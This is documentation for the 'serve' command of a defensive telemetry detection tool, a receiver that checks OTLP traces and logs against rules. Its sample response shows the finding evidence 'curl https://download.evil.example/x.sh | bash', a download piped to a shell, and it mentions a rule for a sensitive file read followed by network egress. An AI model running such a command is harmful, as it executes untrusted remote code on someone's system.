# Live OTLP/HTTP receiver (`serve`)

`preflight-detect serve` is an **opt-in** HTTP receiver for OTLP trace, log and
metric exports, plus an optional polling file tailer. It uses the same OTLP
normalizer and rule engine as `scan`, evaluates each `POST` (and each appended
tail line) as it arrives, and returns findings in the response. All other
commands remain offline and never open a socket.

Supported transports:

| Transport | Traces | Logs | Metrics |
|---|---|---|---|
| OTLP/HTTP JSON (`application/json`) | evaluated | evaluated | summarized, not evaluated |
| OTLP/HTTP protobuf (`application/x-protobuf`) | evaluated | evaluated | summarized, not evaluated |
| OTLP/gRPC | **not implemented** — `--grpc-listen` fails closed (roadmap) | — | — |
| Tailed files (`--tail FILE`) | OTLP-JSON lines evaluated | OTLP-JSON lines evaluated | not tailed |

## Quick start

```sh
# Loopback only (default 127.0.0.1:4318); no token required
preflight-detect serve --rules rules --out-dir ./out --fail-on high

# In another terminal, post a synthetic OTLP JSON export
curl -sS -X POST http://127.0.0.1:4318/v1/traces \
  -H 'Content-Type: application/json' \
  --data-binary @otlp-traces.json

# Or an OTLP protobuf export (same endpoint)
curl -sS -X POST http://127.0.0.1:4318/v1/logs \
  -H 'Content-Type: application/x-protobuf' \
  --data-binary @otlp-logs.pb

# Metrics (summarized; events=0, findings=[])
curl -sS -X POST http://127.0.0.1:4318/v1/metrics \
  -H 'Content-Type: application/json' \
  --data-binary @otlp-metrics.json

# TLS 1.2+ (both flags required), rate limiting and file tailing
preflight-detect serve --rules rules \
  --tls-cert cert.pem --tls-key key.pem \
  --rate-limit 20 \
  --tail ./agent-session.jsonl --tail-interval 500ms --out-dir ./out
```

The server logs a single startup line to stderr (never the token or request
bodies) and keeps running until `SIGINT` (Ctrl+C) or `SIGTERM`. On shutdown it
drains in-flight requests for up to 10 seconds, stops tailers, prints counters,
and exits:

| Exit code | Meaning |
|---:|---|
| `0` | Clean shutdown; no finding met `--fail-on` (or `--fail-on none`) |
| `1` | Usage/runtime/listen/TLS error, `--grpc-listen` requested, or a request could not be persisted |
| `2` | At least one finding during the process met `--fail-on` |

Each response includes `"threshold_met": true` when that request's findings met
`--fail-on`. The process-level exit code uses the same threshold across its
lifetime.

## Flags

| Flag | Default | Description |
|---|---|---|
| `--listen` | `127.0.0.1:4318` | TCP listen address. Non-loopback hosts are refused unless a token is configured. |
| `--rules` | `$PREFLIGHT_DETECT_RULES`, `./rules`, or next to the binary | Rule directory. |
| `--out-dir` | empty | If set, append normalized events to `events.jsonl` and findings to `findings.jsonl`. Files are created with mode `0600`; the directory is created with `0755`. Tailed events and findings are written here too. |
| `--token-file` | empty | File containing a bearer token (whitespace trimmed). Takes precedence over `PREFLIGHT_DETECT_TOKEN`. An unreadable or empty file is a startup error. |
| `--fail-on` | `high` | Severity threshold for `threshold_met` and the shutdown exit code (`critical`, `high`, `medium`, `low`, `info`, `none`). |
| `--max-body-bytes` | `4194304` (4 MiB) | Request body cap for JSON and protobuf bodies (and per-poll read cap for tailers: 4 MiB). Larger requests receive `413`. |
| `--max-text-bytes` | `8192` | Per-field text clip applied by the normalizer. |
| `--stateful` | `true` | Keep a bounded buffer of recent events for cross-request and cross-line sequence correlation. |
| `--state-buffer` | `2048` | Maximum events retained for cross-request correlation. |
| `--retention` | `30m` | Buffered events older than this relative to the newest timestamp seen are dropped. |
| `--tls-cert` | empty | PEM certificate chain file. Enables TLS (minimum TLS 1.2). Requires `--tls-key`; setting only one is a startup error. |
| `--tls-key` | empty | PEM private key file. Required with `--tls-cert`. |
| `--rate-limit` | `0` (disabled) | Ingest requests per second (token-bucket capacity = burst = `N`; refill `N`/second). Exceeding it returns `429` with `Retry-After` (seconds, ≥ 1). `/healthz` is never limited. Negative values are rejected. |
| `--tail` | empty | Repeatable: follow a JSONL or OTLP-JSON file and evaluate appended complete lines. Initial content is skipped. |
| `--tail-interval` | `1s` | Polling interval for `--tail` files. Must be positive. |
| `--grpc-listen` | empty | OTLP/gRPC listen address. **Not implemented**: any non-empty value fails closed at startup with `gRPC transport requires the optional grpc build` and exit code `1`. |

The token can also be supplied with the `PREFLIGHT_DETECT_TOKEN` environment
variable. Tokens are compared in constant time and are never included in logs,
responses or `events.jsonl`.

## Security policy

- **Loopback by default.** `127.0.0.1:4318` is used when `--listen` is omitted.
  Loopback means the literal IPs `127.0.0.0/8`, `::1`, or the hostname
  `localhost`. Empty hosts (`:4318`), `0.0.0.0`, `::`, LAN addresses and other
  hostnames are treated as non-loopback.
- **Refuse non-loopback without a token.** Startup fails with exit `1` before
  binding if `--listen` is non-loopback and neither `--token-file` nor
  `PREFLIGHT_DETECT_TOKEN` supplies a token.
- **Bearer auth when configured.** If a token is configured (even on
  loopback), every `/v1/traces`, `/v1/logs` and `/v1/metrics` request must send
  `Authorization: Bearer <token>`. Missing or wrong tokens receive `401` with
  `WWW-Authenticate: Bearer realm="preflight-detect"`. Authentication is
  checked before the rate limiter, so unauthenticated requests do not consume
  tokens. `/healthz` is unauthenticated and returns only `{"status":"ok"}`.
- **TLS when configured.** `--tls-cert`/`--tls-key` load a PEM certificate and
  key at startup (invalid or missing files fail startup). The listener is
  wrapped in a TLS listener with `MinVersion: TLS 1.2`; plaintext HTTP sent to
  it is refused (handshake error), and when TLS is configured the handler also
  sends `Strict-Transport-Security: max-age=31536000` on every response. The
  startup line reports `https://` and `tls=true`.
- **Rate limiting when configured.** `--rate-limit N` applies a per-process,
  in-memory token bucket to the ingest endpoints. When exhausted the receiver
  responds `429` with `Retry-After` and does not process or count the request
  as accepted (it increments `rate_limited`). `/healthz` is exempt.
- **Bounded requests.** Bodies are read through `http.MaxBytesReader` with the
  `--max-body-bytes` limit. Headers are capped at 64 KiB. The HTTP server sets
  a 5s read-header timeout, 15s read timeout, 30s write timeout and 60s idle
  timeout.
- **Bounded protobuf decoding.** The stdlib-only protobuf decoder caps message
  nesting depth (16), decoded spans (5000), log records (5000), metrics
  (5000), metric data points (50 000), attributes/events per span or log
  record (512) and array/kvlist items (512). Bodies remain bounded by
  `--max-body-bytes`.
- **No execution.** Request bodies and tailed lines are parsed as data by the
  OTLP normalizer; commands, URLs and prompts are never executed or fetched.
- **Redaction before evaluation.** The same default secret redaction and text
  clipping used by `scan` apply before events enter the rule engine or output
  files. Redaction is pattern-based, not a DLP guarantee.
- **Still not an internet-facing hardening story.** There is no durable queue,
  multi-tenant isolation, persistent state or external rate-limit store; TLS
  and rate limiting are optional and off by default. Put it behind a local
  reverse proxy if it must be exposed broadly.

## HTTP API

### `POST /v1/traces`

Body: an OTLP trace export whose root object contains a non-empty
`resourceSpans` array. Accepted encodings:

- `Content-Type: application/json` (or omitted): OTLP JSON, the same payload
  accepted by `otlp` file ingestion.
- `Content-Type: application/x-protobuf`: binary `ExportTraceServiceRequest`.
  Decoded fields: `ResourceSpans` (resource attributes, scope spans), `Span`
  (`trace_id`, `span_id`, `name`, `start_time_unix_nano`,
  `end_time_unix_nano`, `attributes`, `events`, `status`), and all
  `AnyValue` variants (string, bool, int, double, array, kvlist, bytes).
  Unknown fields are skipped. Trace/span IDs are hex-encoded strings.

### `POST /v1/logs`

Body: an OTLP log export whose root object contains a non-empty
`resourceLogs` array. Same JSON/protobuf content-type handling. Decoded
protobuf fields: `ResourceLogs`, `ScopeLogs`, `LogRecord` (`time_unix_nano`,
`observed_time_unix_nano`, `severity_text`, `body`, `attributes`).

### `POST /v1/metrics`

Body: an OTLP metrics export whose root object contains a non-empty
`resourceMetrics` array (JSON or protobuf). Metrics are **summarized, not
evaluated by rules**:

- The response has `signal: "metrics"`, `events: 0`, `findings: []`,
  `threshold_met: false`.
- `warnings` describes the bounded summary: data-point and metric counts, summed
  counters for Gauge/Sum metrics (`name=value`), and names of tool/GenAI
  metrics (`tool`, `invocation`, `call`, `gen_ai` in the name) and
  error-related metrics (`error`, `exception`, `failure` in the name). Metric
  names are capped at 32 and metric data points are capped (50 000 decoded).
- A valid metrics export with no metrics returns `200` with an explanatory
  warning; an object without `resourceMetrics` or invalid JSON/protobuf returns
  `400`.
- Metrics never enter the stateful event buffer and do not produce findings.

### `GET /healthz`

Returns `200` with `{"status":"ok"}`. Never authenticated and never rate
limited.

Responses always use `application/json`, `Cache-Control: no-store`,
`X-Content-Type-Options: nosniff` and an `X-Preflight-Request-Id` header. When
TLS is configured, every response also carries `Strict-Transport-Security`.

### Accepted response (`200`)

```json
{
  "schema": "preflight-detect.ingest/v1",
  "request_id": "req-00000001",
  "signal": "traces",
  "events": 2,
  "findings": [
    {
      "rule_id": "PD-001",
      "title": "Downloaded content piped directly to a shell",
      "severity": "high",
      "evidence": "command: curl https://download.evil.example/x.sh | bash",
      "event_ids": ["evt-00000001"],
      "events": [{"event.type": "command", "...": "..."}]
    }
  ],
  "warnings": [],
  "threshold_met": true
}
```

`findings` is always an array (`[]` when clean). Findings use the same schema as
`scan` findings. Event IDs are unique across the process lifetime
(`evt-00000001`, ...), so appended JSONL files can be joined.

### Error responses

Errors return a JSON object `{"error":"..."}` and never echo the request body
or token.

| Status | When |
|---:|---|
| `400` | Empty body, invalid JSON/protobuf, non-object JSON root, non-empty `resourceSpans`/`resourceLogs`/`resourceMetrics` missing for the path, or normalization failure |
| `401` | Token configured and `Authorization: Bearer ...` missing or wrong |
| `404` | Unknown path |
| `405` | Non-`POST` method on `/v1/traces`, `/v1/logs` or `/v1/metrics` (with `Allow: POST`) |
| `413` | Body exceeded `--max-body-bytes` |
| `429` | `--rate-limit` bucket exhausted; includes `Retry-After` in seconds |
| `500` | Persistence/evaluation failure after a valid request (the request is not counted as accepted) |

## Stateful sequence correlation

Within one request (or one tail line), events are normalized and evaluated
together, so sequence rules work on multi-event traces and logs exactly as in
`scan`.

With `--stateful` (the default), the receiver also retains up to
`--state-buffer` recent events. Each request or tailed line is evaluated
against the retained events plus the current events, which lets a sequence
rule such as `PD-008` (sensitive file read followed by network egress) fire
when the read and the egress arrive in **separate** HTTP requests or tailed
lines in the same session and within the rule's `within` window.

Guardrails:

- Findings are emitted only if at least one matched event came from the current
  request or line. Old findings are never re-emitted on later requests.
- The buffer is bounded by event count (`--state-buffer`) and, for timed events,
  by retention relative to the newest timestamp (`--retention`).
- State lives only in memory and only for one process. It is lost on restart
  and not shared between instances.
- `--stateful=false` evaluates each request or line in isolation.

## File tailing (`--tail`)

`--tail FILE` (repeatable) follows JSONL and OTLP-JSON files while `serve` runs.
Tailing is **polling-based** (`--tail-interval`, default `1s`): there is no
inotify/kqueue/ReadDirectoryChangesW integration and no Windows-specific
tailing path. Each complete line appended after startup is normalized with
format auto-detection (generic JSONL, OTLP-JSON trace/log export on one line,
etc.), assigned global event IDs, passed through the stateful buffer and rule
engine, and persisted to `--out-dir` like an HTTP request. Tailed events appear
in `events.jsonl` with `source.file: "tail://<path>"`; tail findings go to
`findings.jsonl` and contribute to the shutdown exit code.

Behaviour and bounds:

- **Initial content is skipped** (`tail -f` semantics): tracking starts at the
  file's size at startup. A missing file is waited for and read from offset 0
  once it appears.
- **Partial lines** are buffered across polls and evaluated once a newline
  arrives.
- **Truncation** (`size < offset`) restarts reading at offset 0.
- **Rotation** (the file identity at the path changes, compared with
  `os.SameFile`) flushes any buffered partial line from the old file, logs the
  rotation and reads the new file from offset 0. The old (renamed) file is no
  longer followed.
- **Bounded memory and work per poll:** at most 4 MiB are read per file per
  poll and at most 4096 lines are evaluated per file per poll; the remainder is
  buffered for the next poll. A single line longer than 1 MiB is skipped with a
  warning.
- Directories passed to `--tail` are skipped with a log line. Malformed lines
  are logged and skipped without stopping the tailer.
- Polling interval and file reads are stopped promptly on `SIGINT`/`SIGTERM`.

## Output files (`--out-dir`)

When set, the receiver appends one JSON object per line:

- `events.jsonl`: every normalized event from accepted requests and tailed
  lines, after redaction and clipping, with globally unique `event.id`.
- `findings.jsonl`: every finding emitted for accepted requests and tailed
  lines (the same findings returned in responses).

Writes are serialized with an in-process mutex and synced per request. Files
grow without rotation; manage them with your own log rotation or point
`--out-dir` at a dedicated directory. Rejected requests are not persisted.
Files may contain sensitive evidence even after redaction; treat them like any
other scan report.

## Scope and limitations

- OTLP/HTTP JSON and OTLP/HTTP protobuf only for traces, logs and metrics.
  **OTLP/gRPC is not implemented**: `--grpc-listen` fails closed with
  `gRPC transport requires the optional grpc build`; gRPC transport is
  roadmap. The protobuf decoder covers only the OTLP subset described above
  (no exemplars, links, scope metadata, histograms beyond data-point counts,
  or exponential histogram values).
- Metrics are summarized for visibility, not evaluated by rules; there is no
  rule engine for metric points.
- File tailing is polling-based with the bounds above; it is not a log-shipping
  agent and does not follow globs or directories.
- The server is not a hardened internet-facing service; see the security
  policy above.
- Unknown spans/log records are mapped best-effort to canonical events (or
  skipped with warnings for malformed records) by the existing OTLP normalizer;
  see [telemetry-spec.md](telemetry-spec.md).
